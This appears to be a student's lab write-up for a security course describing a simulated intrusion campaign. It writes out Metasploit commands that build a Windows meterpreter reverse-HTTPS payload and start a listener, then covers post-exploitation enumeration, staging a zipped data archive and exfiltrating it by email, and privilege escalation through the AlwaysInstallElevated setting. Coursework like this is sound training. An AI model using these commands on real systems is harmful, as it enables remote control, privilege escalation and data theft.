Trevor Nugent
SEC - 335
First Campaign

# Phase Zero
msfconsole -q #Start console  
set payload windows/meterpreter/reverse_https #Sets payload to a compatible reverse https so the rat uses less obvious traffic  
set lhost 10.0.17.23 #Telling it what IP to listen on  
set lport 14384 #Telling it what port to listen on  
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.23 LPORT=14384 -f exe -o ratPayload.exe  #Create the rat exe and tell it to look for the kali VMs ip & port  
use exploit/multi/handler #Basic handler 
exploit #Start, optionally -j for detached 

# Phase One

Access Vector: RDP, credentials found on dark web.  
Sessions: Displays ID, Name, Type, Information, and Connection for each session.  ID is a sequential ID assigned at session creation.  Name is a name for the session if it has been labeled.  Type is the meterpreter payload type.  Information displays the username and device connected.  Connection shows the source and target IP & port.  
Commands: sysinfo, getuid, whoami

# Phase Two

1. getuid
<img width="363" height="58" alt="Screenshot 2026-10-06 at 12 05 46 AM" src="https://github.com/user-attachments/assets/ec208350-7f21-4358-b65e-685be6af188f" />
Displays the system name and current username

2. sysinfo
<img width="450" height="149" alt="Screenshot 2026-10-06 at 12 06 40 AM" src="https://github.com/user-attachments/assets/cdeac652-affd-4d7e-a98f-11349871610a" />
Most importantly displays the device name, operating system, and architecture.

3. ps
<img width="261" height="482" alt="Screenshot 2026-10-06 at 12 07 42 AM" src="https://github.com/user-attachments/assets/31a58a4f-bcd2-48b2-9e6e-2c5ebe4ca895" />
Dispalys a list of all currently running processes.

4. getprivs
<img width="270" height="245" alt="Screenshot 2026-10-06 at 12 08 16 AM" src="https://github.com/user-attachments/assets/01c981fc-117f-4c5f-8e8c-2e328d4cac26" />
Shows all interesting privileges of the current user.

5. route
<img width="657" height="473" alt="Screenshot 2026-10-06 at 12 08 49 AM" src="https://github.com/user-attachments/assets/c1377623-345b-4a84-afa2-b9051c1fd59b" />
Displays all active network connections.

My custom enumeration script gathers a variety of data on the compromised device, with each command outputting to a different file.  Then I simply compress everything to zip before exfil.

For this I just use the basic zip tool on all common systems and stage it in the home directory for the exposed account for easy access.

<img width="631" height="687" alt="Screenshot 2026-10-06 at 12 23 01 AM" src="https://github.com/user-attachments/assets/7ff80da4-ed41-4d29-8b20-632398dd70e0" />

# Phase Three

Method: SMTP  
Why: Emails are widely common on a corporate network, and it can be very difficult to filter out a random zip file as something that should not leave the network.
Detection: Largely packet destination tracking, deep packet examination, and simply preventing devices from emailing those outside of the network.  Deep packet examination is likely the most important if your mail server is in any way accessible outside the network, and would mostly mean having an automated system strictly search and flag anything that might be property or information that should not leave the network or be otherwise shared.  
<img width="1683" height="1042" alt="Screenshot 2026-10-06 at 6 02 08 PM" src="https://github.com/user-attachments/assets/569edd7a-3c91-415f-8052-1f6127c6addd" />

Unzipped with unzip enumerations_zip.zip -d enumerations

# Phase Four

Vulnerability: Always Install Elevated  
CVE: As far as I'm aware it doesn't have one. 
Cause: Improper registry setting that means all .msi files are run with system privileges, even if run by non admin users.  
Bypass: Since the msi is run elevated, you can use it to make a session have privileges.  

Using local_exploit_suggester payload told me that alwaysinstallelevated was enabled

<img width="813" height="295" alt="Screenshot 2026-10-06 at 8 10 52 PM" src="https://github.com/user-attachments/assets/44a59810-2144-4f42-9f6d-2c1ae7338157" />

Extra Credit (After creating one):

